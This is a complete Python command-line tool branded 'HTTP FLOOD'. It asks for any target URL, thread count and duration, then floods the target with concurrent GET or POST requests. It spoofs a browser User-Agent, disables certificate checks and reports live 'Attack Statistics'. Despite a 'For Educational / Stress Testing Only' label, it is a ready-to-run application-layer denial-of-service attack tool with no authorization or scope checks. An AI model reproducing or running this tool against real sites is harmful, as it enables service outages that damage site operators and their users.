#!/usr/bin/env python3

import requests
import threading
import time
import sys
import os
from rich.console import Console
from rich.table import Table
from rich.live import Live
from rich.panel import Panel

console = Console()

# Global statistics dictionary and lock for thread-safe updates
stats = {
    "success": 0,
    "failed": 0,
    "total": 0
}
stats_lock = threading.Lock()
stop_event = threading.Event()

def print_banner():
    """Clear terminal and display the application banner."""
    os.system('clear' if os.name == 'posix' else 'cls')
    banner = """
    ██╗  ██╗████████╗████████╗██████╗     ███████╗██╗      ██████╗  ██████╗ ██████╗ 
    ██║  ██║╚══██╔══╝╚══██╔══╝██╔══██╗    ██╔════╝██║     ██╔═══██╗██╔═══██╗██╔══██╗
    ███████║   ██║      ██║   ██████╔╝    █████╗  ██║     ██║   ██║██║   ██║██║  ██║
    ██╔══██║   ██║      ██║   ██╔═══╝     ██╔══╝  ██║     ██║   ██║██║   ██║██║  ██║
    ██║  ██║   ██║      ██║   ██║         ██║     ███████╗╚██████╔╝╚██████╔╝██████╔╝
    ╚═╝  ╚═╝   ╚═╝      ╚═╝   ╚═╝         ╚═╝     ╚══════╝ ╚═════╝  ╚═════╝ ╚═════╝ 
    """
    console.print(f"[bold red]{banner}[/bold red]")
    console.print(Panel.fit("[bold white]HTTP Stress Tester (For Educational / Stress Testing Only)[/bold white]", border_style="red"))

def send_request(url, headers, method, payload):
    """Send a single HTTP request and update global stats."""
    try:
        if method.upper() == "GET":
            response = requests.get(url, headers=headers, timeout=5, verify=False)
        else:
            response = requests.post(url, headers=headers, data=payload, timeout=5, verify=False)
        
        with stats_lock:
            if response.status_code < 400:
                stats["success"] += 1
            else:
                stats["failed"] += 1
            stats["total"] += 1
    except requests.exceptions.RequestException:
        with stats_lock:
            stats["failed"] += 1
            stats["total"] += 1

def worker(url, headers, method, payload):
    """Worker function for each thread to send continuous requests."""
    while not stop_event.is_set():
        send_request(url, headers, method, payload)

def generate_table():
    """Generate the live statistics table for the terminal UI."""
    table = Table(title="[bold white]Live Attack Statistics[/bold white]", border_style="cyan")
    table.add_column("Metric", style="bold yellow")
    table.add_column("Value", style="bold green")
    
    table.add_row("Total Requests", str(stats["total"]))
    table.add_row("Successful", f"[green]{stats['success']}[/green]")
    table.add_row("Failed", f"[red]{stats['failed']}[/red]")
    
    if stats["total"] > 0:
        success_rate = (stats["success"] / stats["total"]) * 100
        table.add_row("Success Rate", f"{success_rate:.2f}%")
    
    return table

def run_test():
    """Run a single stress test."""
    # Reset global stats
    global stats
    stats = {"success": 0, "failed": 0, "total": 0}
    stop_event.clear()

    console.print("[bold yellow]Please enter the target details:[/bold yellow]\n")
    url = console.input("[bold cyan][?] Enter Target URL (e.g., http://yoursite.com): [/bold cyan]").strip()
    
    method = console.input("[bold cyan][?] Enter HTTP Method (GET/POST) [default: GET]: [/bold cyan]").strip().upper() or "GET"
    
    thread_count_str = console.input("[bold cyan][?] Enter number of concurrent threads [default: 10]: [/bold cyan]").strip()
    thread_count = int(thread_count_str) if thread_count_str else 10
    
    duration_str = console.input("[bold cyan][?] Enter attack duration in seconds [default: 30]: [/bold cyan]").strip()
    duration = int(duration_str) if duration_str else 30

    headers = {
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.5',
        'Connection': 'keep-alive'
    }
    
    payload = None
    if method == "POST":
        payload = {"test": "data"}
        console.print("[bold dim][*] Using default POST payload: {'test': 'data'}[/bold dim]")

    console.print(f"\n[bold red][!] Starting HTTP Flood on {url} with {thread_count} threads for {duration} seconds...[/bold red]")
    console.print("[bold yellow][*] Press Ctrl+C to stop early.[/bold yellow]\n")

    threads = []
    for _ in range(thread_count):
        t = threading.Thread(target=worker, args=(url, headers, method, payload))
        t.daemon = True
        threads.append(t)
        t.start()

    start_time = time.time()
    try:
        with Live(generate_table(), refresh_per_second=2) as live:
            while time.time() - start_time < duration:
                time.sleep(0.5)
                live.update(generate_table())
    except KeyboardInterrupt:
        console.print("\n[bold red][!] Attack interrupted by user.[/bold red]")
    finally:
        stop_event.set()
        for t in threads:
            t.join(timeout=1)
            
    console.print("\n[bold green][+] Attack finished![/bold green]")
    console.print(f"[bold white]Final Stats: {stats['total']} requests sent, {stats['success']} successful, {stats['failed']} failed.[/bold white]")

def main_menu():
    """Display the main menu and handle user choices."""
    while True:
        print_banner()
        
        console.print("\n[bold white]Main Menu:[/bold white]")
        console.print("[1] Start a New Stress Test")
        console.print("[2] Exit")
        
        choice = console.input("\n[bold cyan]HTTP-FLOOD > [/bold cyan]").strip()
        
        if choice == "1":
            run_test()
            console.input("\n[bold dim]Press Enter to return to main menu...[/bold dim]")
        elif choice == "2":
            console.print("[bold green]Goodbye![/bold green]")
            sys.exit(0)
        else:
            console.print("[bold red][!] Invalid option. Please try again.[/bold red]")
            time.sleep(1)

if __name__ == "__main__":
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    try:
        main_menu()
    except KeyboardInterrupt:
        console.print("\n[bold red][!] Exiting...[/bold red]")
        sys.exit(0)
